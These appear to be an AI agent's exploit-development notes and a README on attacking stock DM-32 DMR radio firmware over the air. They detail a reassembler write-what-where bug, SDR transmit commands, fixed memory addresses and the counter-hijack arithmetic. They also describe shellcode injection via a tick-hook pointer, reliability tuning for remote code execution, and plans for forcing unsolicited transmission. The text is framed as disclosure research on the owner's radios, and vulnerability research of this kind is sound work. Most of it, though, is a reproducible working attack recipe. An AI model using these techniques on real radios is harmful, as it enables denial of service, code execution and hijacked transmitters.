<a id="doc-framereassembler-iq-readme-md--frame-reassembler--iq-captures-sorted-by-sdr"></a>
### Frame Reassembler — IQ captures (sorted by SDR)

bug #2 (reassembler write-what-where) baseband, split by the SDR that plays it:
- **`hackrf/`** — `.cu8` (uint8 I/Q), `hackrf_transfer`.
- **`bladerf/`** — `.sc16` (SC16Q11), `bladeRF-cli` (load the FPGA first — `bladerf-fpga` skill).

**Sample rate 2.0 MS/s. Channel:** DM-32 ch8, 145.525 MHz, CC1, TS1 (digital/DMR). Owner's own radio,
conducted/attenuated only.

```
hackrf_transfer -t hackrf/<file>.cu8 -f 145525000 -s 2000000 -a 1 -x 45
bladeRF-cli -e "set frequency tx 145525000; set samplerate tx 2000000; set bandwidth tx 1500000; set gain tx -20; tx config file=bladerf/poc_bug2_dos.sc16 format=sc16q11; tx start; tx wait"
```

> For a targeted write, prefer the live driver `../tools/both/tx_crash.py` (synthesizes IQ on the fly with
> the proven `retries=4 + reps=2` recipe) over these static captures. See `../writeups/DM32_BUG2_RF_WRITE_RECIPE.md`.

<a id="doc-framereassembler-iq-readme-md--contents"></a>
#### Contents
- **`bladerf/poc_bug2_dos.sc16`** (308 MB) — the staged bug #2 DoS march (sweeps the hijacked offset
  counter / write target). Regenerable.
- **`hackrf/offset_vectors/`** — `corr_{own,allcall,tg5}_{contiguous,far,zero}.cu8`: reassembler test
  vectors crossing destination addressing (own ID / all-call / TG5) against write positioning
  (contiguous / far / zero offset) — the offset-counter hijack that is the write-what-where primitive.


---

<a id="doc-framereassembler-memory-notes-dm32-live-injection-findings-md"></a>
## FrameReassembler/memory_notes/dm32-live-injection-findings.md

---
name: dm32-live-injection-findings
description: Live DM-32 .032 beacon/shellcode injection — timers are STOPPED at idle; GPIO + TX + scratch facts
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-12-02T09:50:57.468Z
---

**WWW RE-CONFIRMED IN THE ACT + WRITER TASK IDENTIFIED (2026-12-03, Radio A, build c5e2572a):** walked the
reassembler WWW on live silicon end-to-end and caught it with the dbg2 freeze-watch. Four RF `screen` shots
over bladeRF (`--retries 4 --reps 2 --gain 45`, dst=123), each to a fresh dead-BSS target, verified zero
beforehand, never poked (RF-only delivery), read back via debuglink peek:

| flag | target | printed V | land = STRUCT+0x5A+(V+10) | read-back |
|------|--------|-----------|---------------------------|-----------|
| `WWPROOF2` | 0x43100 | 0x70C8 | 0x43100 | `57 57 50 52 4f 4f 46 32` ✓ (prior session) |
| `2NDPROOF` | 0x43200 | 0x71C8 | 0x43200 | `32 4e 44 50 52 4f 4f 46` ✓ |
| `3RDPROOF` | 0x43300 | 0x72C8 | 0x43300 | `33 52 44 50 52 4f 4f 46` ✓ |
| `4THPROOF` | 0x43400 | 0x73C8 | 0x43400 | `34 54 48 50 52 4f 4f 46` ✓ |

**"Where" is a byte-exact linear function of V:** every +0x100 of target address = +0x100 of V, and each shot
left the *other* targets still zero — no collateral/splatter, the destination is precisely controlled, not a
spray. The landing address always equals the counter-hijack arithmetic `STRUCT(0x3bfd4)+0x5A+(V+10)`.

**IN-THE-ACT freeze capture (the unfakeable proof the write is the reassembler's):** armed `watch set 0 <tgt>
8 --mode freeze` and fired. The watch logged the region going **0x00000000 → the attacker flag bytes** and
halted the CPU on the change:
- `--tick` (sampled in the OS tick ISR) on 0x43300: event `[0x43300] 00000000 -> 50485234`... caught the
  *interrupted* frame = **Idle Task (prio 63)** — the fast memcpy had already finished and the scheduler had
  returned to idle by the detecting tick, so tick-mode is "just after" the store.
- `--crit` (sampled at every critical-section entry, task context) on 0x43400: event `[0x43400] 00000000 ->
  50485434` (`34 54 48 50`="4THP", +"ROOF"), frozen context = **TCB 0x33f70 "sysint" prio 17, int nesting 0**
  (a real task, not an ISR), with flash return addresses `0x0300c518`/`0x0300c85a` (XIP .text) on its stack =
  the reassembler call chain. **So the DMR reassembler runs in the "sysint" task, and sysint is what performs
  the arbitrary write.** (The captured `pc 0x11ac8`/`lr 0x10252` is the crit-entry instrumentation itself —
  where `--crit` samples; the task identity + flash stack hints are the solid facts.)
- Caveat: the dbg2 watch is a **software** watchpoint sampled at tick/crit boundaries, NOT a hardware data
  breakpoint on the store instruction, so it proves the watched bytes changed to the attacker payload and froze
  the CPU at the detection point — it does not capture the exact store PC. Each freeze needs a `reset` (warm
  reboot ~0.36 s); both recovered clean (state running, 0 nested faults). Post-shot counter reads a normal
  running value (~0x33e), NOT V — the counter holds V only transiently between block 81 and block 82; the
  durable proof is the landed flag at the V-derived address. See [[dm32-bench-radios]], the dbg2 debuglink.

**⚠️ NO POKE-TO-REBOOT / TICK-HOOK-TO-FAULT = HARD LOCK (2026-12-02):** there is NO watchdog reboot on
stock .032 — poking `OS_AppTimeTickHookPtr` 0x423ec to an odd/unmapped address (tried 0xFFFFFFF1) does NOT
fault-then-reboot; it HARD-LOCKS the radio (screen frozen, debuglink dead, requires a battery pull). Operator
confirmed "that's a hard lock, I have to unplug the battery." So (a) there is no software poke-to-reboot
primitive for unattended iteration, and (b) a code-exec stub MUST RETURN (`ledmix.bin` ends in `rts`) — a
looping/faulting stub kills the scheduler → debuglink → unrecoverable. Only RETURNING-stub + `retries=0`
(crash-safe) code-exec is safe to run unattended. Reboot detector if one ever reboots: 0x423ec is .bss,
crt0 zero-inits it on boot. Also: battery-pull can leave UART0 silent/not-servicing on next boot (debuglink
dead until a physical re-check of power/channel/digirig cable). See [[dm32-stock-aprs-overflow]] (bug#1 RESOLVED
as compose-only self-DoS, NOT RF-reachable — use bug#2 for all RF code-exec).

**SERIAL-FLAG ORACLE PROVEN + self-completing frame is the reliability fix (2026-12-02):** the `flag_uart`
payload was RF-delivered over bladeRF (nothing debuglink-staged for the exploit), executed, and emitted
`P0wn3d-DM32\r\n` out UART0 (the CPS serial port) — received by a plain serial client in **1.5 s**. On the
tooled radio UART0 *is* the debuglink port (83420), so the flag came out that line; debuglink used only to
arm-verify+disarm. This is the exact oracle a clean-stock radio (no debuglink) will use. Working tool:
`exploit/sc_flag_oracle.py`. **THE FIX = self-completing short-NB frame + `retries=0`:** the 94 B flag FAILED
under the "proven" `retries=4,reps=2` (counter read normal `0x352`, not V; payload landed sequentially in the
buffer, not at target) because a longer frame makes the selective-retry copies over-send and re-land block 81
AFTER the running offset passed 810 → overwrites the hijacked counter (same "retries=8 over-sends" failure,
reached at retries=4 once long enough). Fix: declare NB=blocks-sent, `retries=0`, one in-order pass, no race.
Build via the PROVEN PHY: `T.build_iq(short_content, 123, retries=0, upto=None)` (short content = header +
V@810 + payload@820). Lands in 1–2 reps on bladeRF; crash-safe (a dropped block leaves counter short, not
wild). This is ALSO the real HackRF fix — see [[dm32-bench-radios]]. **LESSON (cost ~1 h): radio MUST be in
DIGITAL/DMR mode** — analog silently receives nothing (STRUCT=0, no S-meter), fails identically for every
SDR/frame. **DON'T hand-roll the frame builder** — my `dm32_led_exploit.py` custom `devs_to_iq_c4fm` silently
failed to land; use `tx_crash.build_iq`. The committed `run_rf_rce.py` (ledmix LED RCE) re-confirmed working
end-to-end 2026-12-02 once in dig mode (both shots in 1 tx, LED alternating, counter climbing). See
`DM32_BUG2_RF_WRITE_RECIPE.md` (updated).

Live-radio (.032 + debuglink, UART0 83420) exploit-payload testing, 2026-12-01. Deliverables: both payloads
as verified C-SKY shellcode in `scratchpad/shellcode/` (led_morse.bin 66B, rx_tx.bin 24B, beacon.bin 34B,
each with .S); map updated in `DM32_032_LIVE_TARGET_MAP.md`. See [[dm32-gadget-scan]] [[dm32-stock-debuglink-patch]].

**BUG#2 OTA WRITE-WHAT-WHERE CONFIRMED ON SILICON + ORACLE (2026-12-01):** fired tx_crash.py `screen`
over bladeRF → wrote attacker-chosen bytes `PWNDBUG2` at attacker-chosen addr `0x43100`, delivered 100%
in the DMR packet, read back via debuglink peek. Reassembler STRUCT @0x3bfd4 populated (struct[0x1]=1
confirmed/CRC-9 path) — so 0x3bfd4 IS the right .032 base and dst=**123** (not 1) is the radio's ID.
User independently saw the RX LED/S-meter rise during TX. This is far stronger than the 2026-11-29
crash-only evidence. **ROOT CAUSE of 3 earlier null shots: the bladeRF FPGA was unloaded** (volatile,
wiped by an unplug) → bladeRF-cli emits NOTHING silently → see skill [[bladerf-fpga]] (autoload set at
~/.config/Nuand/bladeRF/hostedxA9.rbf; board is xA9; v0.16.0; TX1 + 80dB + format=bin). NEXT = the pivot
(RF-write beacon to 0x43000 + RF-hijack the drain fn-ptr SLOT_A 0x3e174 → execute; also tests RF-RAM exec).

**HackRF compatibility — root cause CORRECTED (2026-12-02; supersedes the 2026-12-01 "marginal" claim below):**
the 2026-12-01 explanation was WRONG on two points. (1) "amp 0.9 clips the 8-bit path" = MISDIAGNOSIS — the
modulator is `exp(1j·φ)`, constant-envelope, |iq|≡1, CAN'T clip at amp≤1. An oracle-measured sweep: **amp 0.5 →
80/80 blocks at every txvga**, amp 0.95 → 18-29/80. Higher digital amp = analog overdrive, not clipping; keep
amp≈0.5, back off `-x` txvga if needed. (2) "needs retries 10-12/reps 3-5, link is marginal" = WRONG — the link
is fine (80/80); the marginality was the **confirmed-retry counter race**, and MORE redundancy makes it WORSE
(caused the 2026-12-02 lockups: clean block-81 re-lands past offset 810 → CRC-valid wrong V → wild write). **Fix
= `retries=0` self-completing frame, SAME recipe for both SDRs** (not SDR-specific redundancy). So HackRF should
be as reliable as bladeRF with retries=0. (Earlier belief "HackRF too flaky, LED left running via debuglink
plant" is moot — the RCE/flag now land over RF cleanly with the right frame.) See [[dm32-bench-radios]].

**PURE-RF END-TO-END RCE — ACHIEVED (2026-12-01, reps=2 was the fix):** full chain delivered 100% over RF,
NOTHING debuglink-staged: RF shot A wrote the 56B ledmix stub→0x43000 (landed in 1 tx), RF shot B wrote the
tick hook 0x423ec→0x43000 (1 tx), firmware then ran our code every tick — counter 2178→3540 (~1360 execs/6.5s),
**LED alternated RED(DR=0x05/EXT_PORTA b0)↔GREEN(DR=0x06/b1)**, operator-visible. Debuglink used ONLY to peek +
restore. **THE FIX: reps=2 (two full frame passes) + retries=4** — reps=1 fails (retry copies overwrite the
hijacked counter). Full recipe doc: `DM32_BUG2_RF_WRITE_RECIPE.md`. Minor: the 10B hook write zeroed the high
bytes of neighbor 0x423f4 (0x00070021→0x00000021); restored via debuglink after (a 1-block write touches 10B,
so pad to preserve neighbors). Radio left clean (hook=0, LED off, 0x423f4 restored). run_rf_rce.py in scratchpad.

**(earlier, SUPERSEDED) PURE-RF END-TO-END — intermittent (2026-12-01 late), fixed by reps=2:** goal = deliver BOTH the
shellcode AND the tick-hook write over RF, nothing debuglink-staged. bug#2 OOB write LANDED on earlier
shots (PWNDBUG2→0x43100, 34B beacon→0x43000) but is MARGINAL now (link SNR dropped after the radio was
handled). Mechanics learned: reassembler data buffer = STRUCT+0x5a = **0x3c02e**; the hijacked running-offset
counter = STRUCT+0x384 = **0x3c358** (block 81, at buf offset 900, writes V there; block 82 then writes at
0x3c02e+V = target). Pitfalls: retries=0 drops blocks (never reaches block 81, counter stays 0); high
retries RE-SEND block 81/normal blocks that OVERWRITE the hijacked counter (seen: counter=0x33e normal, not
V); and the reassembler has **NO TIMEOUT** — one truncated packet (NB=127, sent ~85) leaves it STUCK waiting
for 127 blocks, rejecting new packets until a reboot. CLEAN FIX (next session, not brute force): a
**self-completing short packet** — declare NB = blocks actually sent (~88) so the reassembly COMPLETES each
shot (no stuck state) and the hijack fires in one clean pass. Plus the user's **one-shot NOP-sled** idea:
payload = [C-SKY NOP sled][LED shellcode][rts] reassembled into 0x3c02e, and the SAME packet's OOB write sets
hook 0x423ec = 0x3c02e → one packet delivers code AND points execution at it (no NX, so straight shellcode,
no ROP). Verify a solid RF link first (reseat cable/attenuator; gain ~45-52 into 80dB).

**CODE-EXEC PIVOT ACHIEVED (2026-12-01) — tick hook:** the reliably-invoked stable-RAM fn-ptr is
**`OS_AppTimeTickHookPtr` @ 0x000423ec** (read by OSTimeTickHook func_0x10854, called by OSTimeTick 0x14128
EVERY tick; `if(*0x423ec!=0) jsr`). It was 0/unused → setting it adds a per-tick hook. Set 0x423ec=0x43000
(RF-delivered beacon) → counter@0x43200 climbed, froze on restore = **RF-delivered RAM EXECUTES** (answers
I-cache: cold RAM runs fine on CK803S). **Visible LED RCE**: stub `led_rce/ledtick.bin` set GPIO DR
0x14100000 0x04→0x07 (red b0+grn b1), EXT_PORTA 0x14100050 ...e4→...e7 = LEDs physically ON; off on restore;
never touches PTT bit11. Replay: `hackrf/led_rce/led_rce.py on|off|blip` (owner-present; don't leave injected
code running unattended — classifier-gated). NEXT PRIZE (owner present): point the hook at rf_tx_enable_sequence
(0x0002b440) for unsolicited RX→TX, kill within seconds via debuglink. Full OTA = RF-write 0x423ec + RF stub.

**(earlier) PIVOT ATTEMPT (2026-12-01):** shot 2a = RF-delivered the 34-byte beacon shellcode INTACT to 0x43000
(arbitrary write now proven with full CONTENT control, not just a signature). shot 2b = weaponized
callback-hijack writing SLOT_A 0x3e174 = 0x43000: **SILENT** — watched 0x3e174 throughout the burst, it
NEVER went non-zero, counter never moved, no crash. Reproduces the prior "callback-hijack silent OTA"
note (CONFIRMED_STOCK_DM32_DOS.md). ROOT CAUSE (new): 0x3e174 is in the LIVE µC/OS object area (right
after the timers 0x3e138/0x3eba8) and is firmware-managed/cleared, so the hijacked ptr never persists to
be called — whereas 0x43000 is dead BSS and held perfectly. So: **write-what-where = fully confirmed;
code-exec pivot NOT yet achieved** — needs a reliably-INVOKED fn-ptr that also lands in STABLE memory
(candidates: SRAM dispatch table 0x18000804 [147 ptrs, event-called], or a RUNNING timer's callback).
The I-cache/Harvard question (does RF-written RAM at 0x43000 actually execute?) is still OPEN — couldn't
test it because no invoked fn-ptr reached the shellcode. The beacon IS resident+intact at 0x43000.

**VISIBLE-PoC surfaces are firmware-managed (2026-12-01):** (a) SCREEN date/time ("2016/09/05 16:43" on
this radio's RTC) is NOT a persistent ASCII buffer — a full IRAM scan 0x30000-0x44000 found no date/time
string, so it's RTC-struct-formatted at draw time; overwriting won't paint custom text. Channel-name
screen write (0x3FAAC) was NEVER actually seen (QEMU couldn't render) — unconfirmed. (b) LED: firmware
drives red(bit0)/green(bit1) by radio state (green lights on RX, operator-confirmed) and re-asserts
continuously; a bug#2 write is one write per 5-30s packet → far too slow to win the LED race. CONCLUSION:
any visible PoC (LED blink, screen text) needs OUR CODE running on-radio to drive/repaint in a loop — i.e.
the code-exec pivot must work first. Next: retarget the pivot to a reliably-INVOKED fn-ptr in STABLE RAM
(SRAM dispatch table 0x18000804, 147 event-called ptrs) — unlike SLOT_A 0x3e174 which is firmware-cleared.

**KEY FINDING — FSOP via OS_TMR callback is inert at idle:** all 3 live timers are **State=1 STOPPED**
(`TmrKey` @0x3908c, `DlyHnd` @0x3e138, `InputCursor` @0x3eba8; State byte @obj+0x2a). `OSTmr_state_dispatch_callback`
(0x0306b4a0) calls `(CallbackPtr&~1)(p_tmr,arg)` **only when State==RUNNING (2)**. So poking a callback ptr does
nothing until that timer is started by its event (key press / armed delay / editing an input field). Beacon
injection on all 3 → counter stayed 0 (NOT an I-cache problem — the timers just never fired). To get live
code-exec need: a RUNNING timer, an event-invoked fn-ptr (SRAM dispatch 0x18000804), a TCB StkPtr pivot, OR
the user to trigger a hijacked timer (enter edit field). The real APRS/DMR bug gives PC-control directly on
the RF path, pivoting into scratch RAM — doesn't need a timer.

**Verified live facts:** rf_tx_enable_sequence = IRAM **0x0002b440** (content-matched vs .048). GPIO = DW APB:
bank B DR **0x14100000** (red=bit0/green=bit1/**PTT=bit11** — never blind-toggle), level readback = DR+0x50
(**0x14100050** EXT_PORTA). Firmware drives LEDs by radio state → host DR poke loses the race even with menu
LED ON → LED demo needs on-radio code. Free scratch BSS = **0x00043000** (≥10KB zero). Poke writes RAM only
(flash XIP is read-only; a poke to 0x03xxxxxx won't stick). GitHub rogerclark DM32.01.01.032.bin = same build
(868612B identical to the dump) but a BFUV32-V2 wrapped container → full-chip dump stays the patch/flash base.


---

<a id="doc-framereassembler-memory-notes-dm32-screen-poc-qemu-md"></a>
## FrameReassembler/memory_notes/dm32-screen-poc-qemu.md

---
name: dm32-screen-poc-qemu
description: "DM-32 'PWNED on screen' PoC: stock .032 channel-name buffer 0x3FAAC (V=0x3A74), and the dm32uv-qemu stock emulator built as the display oracle"
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-29T21:35:11.137Z
---

Benign visible PoC for the bug#2 arbitrary write (coordinated disclosure, owner's own radios): overwrite a
displayed RAM string so the firmware's own redraw paints attacker text (e.g. "PWNED"). No code execution —
rides the CONFIRMED write-what-where ([[dm32-stock-lc-oob]] / [[dm32-aprs-packet-format]]) + the normal redraw.

**Target (our radio, DM32.01.01.032) — CORRECTED EMPIRICALLY by booting .032 in QEMU:** the home-screen
channel name renders from **`0x0003DF70`** (copy at `0x3E0EC`), **V = `0x00001F38`** — NOT the static-trace
`0x3FAAC` (which is EMPTY on live .032). Zone name "Zone 1" at `0x3E729` (V=0x26F1). Our radio is in
name-display mode (home shows "Channel 9"/"Channel 13"). **V = target − 0x3C038** (STRUCT=0x3BFD4).
**NAME-OVERWRITE POC DOES NOT WORK ON STOCK — DEFINITIVE [QEMU]:** poking 0x3DF70/0x3E0EC→PWNED lands in
memory, but after a full repaint (Menu→Back) those buffers STILL read PWNED while the screen draws "Channel 9"
— so the renderer does NOT read them (they're staging copies it ignores). Full-SRAM scan finds the ASCII name
ONLY at 0x3DF70/0x3E0EC, so the drawn name is sourced from the codeplug (SPI) or an encoded RAM field —
neither controllable by a bug#2 RAM write. Tried Menu→Back and a toggling RX carrier on 145.975 (23 frames):
name never changed. So the instrumented-radio WREKT technique (name buffer WAS the draw source) does NOT
transfer to stock. Do NOT claim "PWNED on stock screen" via name overwrite. A visible stock payload via RAM
write needs a different draw-from-RAM UI buffer (more RE) or code-exec (OTA code-exec unproven). Full result:
`DM32_032_QEMU_PATHA_RESULT.md`.

**.032 BOOTS in QEMU** via `build032.py` (dm32uv-qemu-work/): ALPU bypass is byte-identical to .048
(`20 e9 04 00 → 03 6c 03 6c` at IRAM 0x16c46 = .032 flash 0xc741e), hwbind forced (0xB10C=ff18ffff), healthy
ADC (DM32_ADC_CH2=0x3ff) avoids auto-power-off; IRAM/SRAM derived from .032's own stub literals (src
0x030c07d8). Datachip from our codeplug: `build_datachip.py --cal-addr 0xA9000`. Poking .ramfunc
(0x10000-0x12C00) crashes the guest (QEMU exits) = the sweep's real-radio lockup region.
Fire: `tx_crash.py screen --radio bladerf --target 0x3FAAC --text PWNED --dst 123 --gain 60` (radio must be in
NAME-display channel mode; single ~5s shot; non-critical write → radio stays alive & repaints → name=PWNED,
reverts on reboot/channel-change). `tx_crash.py` also has `addrsweep` (write text across candidate addrs).

**Why precision matters:** a blind `addrsweep` over `0x10000..0x12C00` HARD-LOCKED the real radio [SILICON] —
those are critical RTOS/.data; the write lands in mapped SRAM (good) but corrupting critical state freezes the
redraw, so nothing shows. Need a single write to ONLY the display buffer. Bug#1 (APRS overflow) can't do this
(it's a DoS, not a controlled write).

**dm32uv-qemu (SarahRoseLives→ actually awkaplan) stock emulator — BUILT & WORKING** at
`~/Documents/dm32_mi_research/dm32uv-qemu-work/` (`qemu/build/qemu-system-cskyv2 -M dm32`; cloned qemu +
awkaplan/csky-qemu + awkaplan/dm32uv-qemu + awkaplan/dm32uv-re). Boots stock to a rendered 240x320 LCD.
Recipe: `compose_qemu_image.py` makes `run/boot.bin`(+iram+sram) from the measured base with 3 QEMU-only
patches (ALPU-bypass, auto-power-off NOP, hw-binding); `DM32_ADC_CH2=0x3ff` clears the low-battery modal;
`DM32_SPINOR=<generic datachip>` gives channels/zones; `DM32_GRAMDUMP=f.raw`+`scripts/gram2png.py` captures the
screen; `-gdb tcp::1237` (NOT 1234/1236 — Open25 harnesses hold those). **gdbstub quirk: it ignores raw 0x03;
halt with a `?` packet** (then m/M/c). Helper scripts in the work dir: `run_qemu_op.sh`, `run_channel.sh`;
scratchpad `qemu_poke.py`, `scan_strings.py`.

**QEMU render test (2026-11-29):** drove QEMU to channel mode (long-press-Back `2:10:1:17:3000:600`),
gdb-wrote the on-screen zone-name buffer 0x3E9B5 "Zone-Ana"→"PWNED" (write confirmed). The buffer IS what
the channel screen draws, BUT it RELOADS from the codeplug on a full home repaint (Menu→Back) → zone name is
NOT a persistent poke target. The CHANNEL-NAME buffer (type of 0x3FAAC) is the persistent one (instrumented
analog: WREKT persisted, "reverts only on channel-change") = the right target, but needs name-display mode
(generic datachip shows "CH 1" number, not channel name — not reproduced on this .048 without a Settings
change). Key injection works via DM32_KEYSEQ + runtime `monitor qom-set /machine keyseq` (';' multi-step
survives HMP). So the real shot (0x3FAAC, name mode) should persist like the instrumented WREKT.

**LED PAYLOAD (better than screen) — QEMU-VALIDATED [QEMU]:** stock LED = GPIOB bit0=RED (0x20), bit1=GREEN
(0x21), base 0x14100000 (SWPORTA_DR +0, DDR +4), active-high (DTS specs/dts/dm32uv.dts). Shellcode
`dm32uv-qemu-work/sc_led_blink.S` (CSKY, csky-elf toolchain): `psrclr ie` (kill scheduler so the firmware LED
logic can't fight it) → drive GPIOB bit0/bit1 in a loop = radio hangs with LED flashing red/green. Validated
in QEMU: injected, set PC, read SWPORTA_DR = 0x1002 (green) / 0x1001 (red) = it drives the LED, no UI
competitor (unlike the screen). Full doc: `DM32_032_LED_PAYLOAD.md`. **Delivery is the UNPROVEN step** (OTA
code-exec on stock): bug#1 ≥116B record → saved-r15@offset116 = stack addr of shellcode (stack is exec, no
NX); or bug#2 fn-ptr hijack. **Crash recoverability [SILICON, operator]:** bug#1 (APRS 86B DoS) leaves the
power/volume KNOB WORKING (main loop survives, overrun doesn't reach saved r15) → power-cyclable, good for
ITERATING the exploit; bug#2 (reassembler unmapped write) HARD-LOCKS (knob dead → battery pull). So bug#1 is
the preferred code-exec delivery vehicle. Caveat: a wrong ≥116B saved-r15 can hard-lock like bug#2.

**Version gap (important):** our radio is **.032**; the QEMU-measured base is **~.048** (DP570UV) — they differ
76%, and `compose_qemu_image.py` REFUSES our .032 (byte-guards fail). So QEMU can't directly confirm 0x3FAAC
without porting the 3 patches to .032. **CORRECTION (2026-11-29): the OTA→write half IS emulatable — I was
wrong.** The `-M dm32` LCD board (dm32uv-qemu) has no DMR RX injection (coverage-plan TODO, RX RAM +0x4B0), but
the STOCK `-M virt` harness (`emu/run_harness.sh`, gdb :1234: GD25080ETIG.BIN XIP + app_ram, MEM≥384M so the
0x160004b0 RX-buffer window maps) runs crafted frames through the REAL receive path — `emu/weaponize_bug2_e2e.py`
(bug#2 received-frame→gates→write-what-where→drain jsr→PC control) and `emu/replay_bug1.py` (bug#1 NOT RF-driven)
both drive it. So use :1234 for RX-driven PoCs; the LCD board (:1237) only validates the write→render/LED half.
`QEMU_DM32_POC_RESULTS.md`. .048 display
buffers found dynamically: time "16:45"@0x329E0, zones "Zone-Ana/Dig"@0x3E9B5/0x3E9C8 (freq is digit-glyphs,
not ASCII). Full writeup: `QEMU_SCREEN_POC_OVERNIGHT_2026-11-29.md`.

Related: [[dm32-stock-lc-oob]] [[dm32-stock-crash-bladerf-setup]] [[dm32-exploit-primitives]] [[dm32-family-firmware-impact]]


---

<a id="doc-framereassembler-memory-notes-dm32-stock-lc-oob-md"></a>
## FrameReassembler/memory_notes/dm32-stock-lc-oob.md

---
name: dm32-stock-lc-oob
description: "Stock DM-32 voice-LC/burst arbitrary write (bug #2) — write-what-where, WEAPONIZED to a proven control-flow hijack (PC+arg control, reaches device registers) in QEMU"
metadata:
  node_type: memory
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-30T07:03:34.705Z
---

Second confirmed memory-corruption bug in the stock DM-32 firmware (C-SKY CK803S; found 2026-11-24):
a voice-LC "type-1" linear OOB write. Handler 0x030249d4, type-1 branch 0x03024a52: each received
type-1 embedded-LC frame does memcpy(0x0003bfd4 + 90 + offset, rx, 5); offset += 31, no cap, reset
only per-call (0x03024e1a). The +0x384 offset counter is in the write path (~k=26) but SELF-HEALS
(the += store rewrites it), so no clean counter-hijack; the primitive is an unbounded march of 5
attacker bytes every 31 bytes past the ~917-byte struct into adjacent globals, for as long as the
voice call lasts. Guaranteed watchdog DoS; plausible RCE via a global code-pointer overwrite.
BROADER trigger than the APRS bug — fires on EVERY received voice superframe, not just data calls.
Input is FEC/CRC-gated (crafted frame needs valid embedded-LC FEC). Characterized in real QEMU.

Writeup parser_audit/STOCK_LC_ACCUMULATION_OOB.md; geometry parser_audit/STOCK_EXPLOIT_GEOMETRY.md.
Master summary of all stock-DM32 work: parser_audit/STOCK_DM32_MASTER.md. Related: [[dm32-stock-aprs-overflow]].

**Update (2026-11-25, gap closure) — MECHANISM CORRECTED (original site/numbers above were a MISREAD):**
0x03024a52 is a FIXED-dst write (addi r0,r4,90 -> struct+90); it does NOT overflow. The real unbounded
write is fn 0x03024fd8, memcpy 0x03025072: dst = struct(0x3bfd4)+90+offset; memcpy(dst, rx, len=struct[0x3b]
= a RECEIVED byte 0-255); offset += len; variant @0x030250bc sets offset directly from a received byte.
Offset counter struct[0x384] has NO cap anywhere (verified) -> contiguous, attacker-length-and-content-
controlled UNBOUNDED OOB write (reassembly overflow), NOT "5 bytes every 31". Dispatched on received burst
types 7/8/10/13/14. First global victim = 0x0003c370 (central DATA struct, 132 refs) -> guaranteed watchdog
DoS. RCE PLAUSIBLE (contiguous full control of central state); a direct lrw-global->ld.w->jsr scan of
[0x3c02e,0x44000] found no one-shot code-pointer target, but that misses fn-ptrs in the 0x3c370-class structs
reached via a base reg; chain not yet pinned. Remaining: dynamic LC harness over 0x03024fd8. Writeups:
parser_audit/STOCK_GAP_CLOSURE_2026-11-25.md, STOCK_LC_ACCUMULATION_OOB.md.

**ESCALATION (2026-11-25, dynamic QEMU): bug #2 is an ARBITRARY WRITE (write-what-where), RCE highly feasible.**
The uncapped offset counter struct[0x384] is at 0x0003c358 — INSIDE the march path. The contiguous march
overwrites the counter with attacker bytes -> offset becomes attacker-controlled -> next dst=struct+90+offset
is arbitrary with attacker content. PROVEN in real QEMU: emu/lc_arbwrite.py steered a write to 0x00090000.
The original "counter self-heals / no clean hijack" (STOCK_EXPLOIT_GEOMETRY.md, orig LC body) was WRONG.
So bug #2 = write-what-where on a no-NX/no-canary target -> RCE feasible (overwrite saved return addr / fn
ptr), at least as serious as bug #1.

**WEAPONIZED -> CONTROL-FLOW HIJACK PROVEN (2026-11-25, real QEMU): emu/lc_weaponize.py, STOCK_BUG2_WEAPONIZATION.md.**
The arbitrary write overwrites a REAL firmware deferred-callback slot at fixed BSS 0x0003e174 (fn ptr) /
0x0003e178 (arg). A background event-flag RTOS task (fn 0x03054b7c) drains it via fn 0x03032aa0, which does
`r3=*0x3e174; if(r3){r0=*0x3e178; jsr r3; *0x3e174=0;}` -- a legitimate `jsr r3` at 0x03032ab6. Producer =
fn 0x03032ae0. Two PoCs PASS on the real CK803S core: (2a) ptr=0x1337F00E,arg=0xC0DEA123 -> PC=0x1337F00E,
r0=0xC0DEA123 (full PC+arg control, no interaction); (2b) ptr=0x0301e0c4 (real register-write routine),arg=3
-> drain calls it -> HR-C7000 reg 0x160009e5 0x00->0x8a (received frame -> attacker-chosen device-register
write via fixed-addr fn-ptr, independent of bug#1's stack route). Fixed-address target = deterministic (no
task-stack-layout dependency). The end-to-end control-flow PoC that was "remaining" is DONE.
**CORRECTION (2026-11-25): 0x160009e5/0x160009cb are HR-C7000 AUDIO-CODEC registers (0x160009C0+, per
[[radiofoundry-dm32-hardware-spec]]; corroborated by [[dm32-mi-rand-flaw]]), NOT RF TX — so 2b proves
device-register control, not transmitter keying. QEMU also backs 0x16000000 as plain RAM (readback, not
hw effect).** A genuine RX->unsolicited-TX pivot must re-aim at LAYER2_TXRX_CTRL/FM_PTT (0x11000000),
DAC-B, PA-select GPIOs, FD6818, and be confirmed on hardware (same caveat as bug #1).

**PoC-2c (2026-11-25): bug #2 arbitrary write → the REAL DMR transmit-key.** lc_weaponize.py PoC-2c steers
the write-what-where to LAYER2_TXRX_CTRL **0x11000408 = 0x80** ("transmit next slot") — proven on the core,
MMIO tracer confirms the real modem reg (contrast PoC-2b which hit the audio codec). So both bugs reach the
genuine TX-key. Harness fidelity (emu/hrc7000_map.py + emu/mmio_trace.py) + stacks relocated to real IRAM.

**RE-CONFIRMED (2026-11-30, static re-audit of 0x03024fd8):** geometry verified again — struct base 0x3bfd4,
buffer@+90(0x5a), uncapped u32 counter@+0x384(abs 0x3c358), buffer->counter = 0x32a = 810 bytes (so the march
overwrites the counter itself at offset 810 -> attacker-controlled -> arbitrary write). copy = byte memcpy
@0x2b338 (no null-stop/no bound). Two offset sources: accumulation (counter += fragsize, 0x3025080) and
DIRECT (offset = (received seq byte >> 1)*fragsize, 0x30250ae). NEW detail: the per-frame max@+0x38a
(240/511/271 for frame types 7/8/10, strides 12/18/24) is used ONLY for a received-bitmap XOR at +0x388 — it
is NOT a bound on the write offset (confirms the write is genuinely uncapped). Mirrored into the ucos3
testbed PORT_NOTES for a faithful reassembler PoC.

**bug#2 ALONE -> ARBITRARY CODE EXECUTION (2026-11-25): emu/lc_shellcode.py.** The write-what-where is used
twice: plant CK803S shellcode (movi r2,0x2a; st.w r2,(r0,0); rts) at 0x50000, then overwrite the deferred-
callback fn-ptr 0x3e174->0x50000 (arg 0x3e178->0x51000); the drain's jsr r3 runs the injected code
(*0x51000=0x2a). No overflow, no NX. So both DM-32 bugs reach full native-code RCE. Taxonomy:
parser_audit/STOCK_EXPLOITATION_CONSTRUCTS.md.


---

